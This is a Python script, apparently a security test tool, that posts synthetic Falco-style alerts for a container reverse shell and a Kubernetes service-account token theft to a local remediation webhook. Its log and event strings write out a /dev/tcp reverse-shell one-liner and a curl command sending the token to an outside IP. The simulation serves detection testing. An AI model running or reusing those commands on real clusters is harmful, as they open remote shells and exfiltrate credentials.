#!/usr/bin/env python3
"""
CoreOps MITRE ATT&CK Threat Simulator
Simulates real container runtime security exploits to test:
- Falco eBPF runtime detection rules
- Autonomous Security Incident Remediation Controller
- Zero-Trust network quarantine & forensic audit capture
"""

import os
import sys
import time
import json
import logging
import argparse
import requests
from datetime import datetime

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] [CYBER-ATTACK-SIM]: %(message)s")
logger = logging.getLogger("attack-simulator")

OPERATOR_WEBHOOK_URL = os.getenv("OPERATOR_WEBHOOK_URL", "http://localhost:8088/api/v1/security-events")

def simulate_terminal_shell_spawn(target_container: str = "orders-service", pod_name: str = None, namespace: str = "default"):
    """
    Posts a Falco-shaped JSON event for MITRE ATT&CK T1059.004.

    This does not spawn a shell and does not go through Falco. Pass pod_name
    from `kubectl get pods` when the operator should label a real pod.
    """
    logger.warning("===================================================================")
    logger.warning(f"🚨 INITIATING ATTACK: MITRE ATT&CK T1059.004 (Spawned Shell in Container)")
    logger.warning(f"   Target: {target_container} | Process: /bin/bash -i >& /dev/tcp/198.51.100.1/4444 0>&1")
    logger.warning("===================================================================")
    
    event_payload = {
        "event_id": f"evt_{int(time.time()*1000)}",
        "rule": "Terminal shell in container",
        "priority": "Critical",
        "output": f"Notice A shell was spawned in a container with an attached terminal (user=root user_loginuid=-1 container_id=c8f9021a container_name={target_container} image=coreops/orders:latest command=bash -i pgid=12403 cmdline=bash -i)",
        "output_fields": {
            "container.id": "c8f9021a83b2",
            "container.name": target_container,
            "container.image.repository": "coreops/orders",
            "proc.cmdline": "/bin/bash -i",
            "proc.name": "bash",
            "proc.pcmdline": "python main.py",
            "user.name": "root",
            "k8s.pod.name": pod_name or f"{target_container}-synthetic",
            "k8s.ns.name": namespace
        },
        "time": datetime.utcnow().isoformat() + "Z"
    }

    try:
        resp = requests.post(OPERATOR_WEBHOOK_URL, json=event_payload, timeout=5)
        logger.info(f"Falco-shaped event dispatched to CoreOps Operator. Status: {resp.status_code}")
        logger.info(f"Operator Response: {resp.text}")
    except requests.exceptions.RequestException as e:
        logger.error(f"Failed to transmit Falco-shaped event to Operator at {OPERATOR_WEBHOOK_URL}: {e}")

def simulate_service_account_token_scrape(target_container: str = "payment-service", pod_name: str = None, namespace: str = "default"):
    """
    Posts a Falco-shaped JSON event for MITRE ATT&CK T1552.007.

    This does not read a service-account token. Pass pod_name when the
    operator should label a real pod.
    """
    logger.warning("===================================================================")
    logger.warning(f"🚨 INITIATING ATTACK: MITRE ATT&CK T1552.007 (K8s ServiceAccount Token Scrape)")
    logger.warning(f"   Target: {target_container} | Path: /var/run/secrets/kubernetes.io/serviceaccount/token")
    logger.warning("===================================================================")

    event_payload = {
        "event_id": f"evt_{int(time.time()*1000)}",
        "rule": "Read sensitive file untrusted",
        "priority": "Critical",
        "output": f"Critical Sensitive file opened for reading (file=/var/run/secrets/kubernetes.io/serviceaccount/token container_name={target_container} proc=curl)",
        "output_fields": {
            "container.id": "f104d9a2b53e",
            "container.name": target_container,
            "container.image.repository": "coreops/payment",
            "proc.cmdline": "curl -H @/var/run/secrets/kubernetes.io/serviceaccount/token https://198.51.100.22/exfil",
            "proc.name": "curl",
            "user.name": "appuser",
            "k8s.pod.name": pod_name or f"{target_container}-synthetic",
            "k8s.ns.name": namespace,
            "fd.name": "/var/run/secrets/kubernetes.io/serviceaccount/token"
        },
        "time": datetime.utcnow().isoformat() + "Z"
    }

    try:
        resp = requests.post(OPERATOR_WEBHOOK_URL, json=event_payload, timeout=5)
        logger.info(f"Falco-shaped event dispatched to CoreOps Operator. Status: {resp.status_code}")
        logger.info(f"Operator Response: {resp.text}")
    except requests.exceptions.RequestException as e:
        logger.error(f"Failed to transmit Falco alert to Operator at {OPERATOR_WEBHOOK_URL}: {e}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="CoreOps MITRE ATT&CK Threat Simulator")
    parser.add_argument("--attack", type=str, choices=["shell", "token-scrape"], default="shell", help="Attack pattern to simulate")
    parser.add_argument("--target", type=str, default="orders-service", help="Target container name recorded in the event")
    parser.add_argument("--pod", type=str, default=None, help="Real pod name to put in k8s.pod.name")
    parser.add_argument("--namespace", type=str, default="default", help="Namespace to put in k8s.ns.name")
    args = parser.parse_args()

    if args.attack == "shell":
        simulate_terminal_shell_spawn(args.target, pod_name=args.pod, namespace=args.namespace)
    elif args.attack == "token-scrape":
        simulate_service_account_token_scrape(args.target, pod_name=args.pod, namespace=args.namespace)
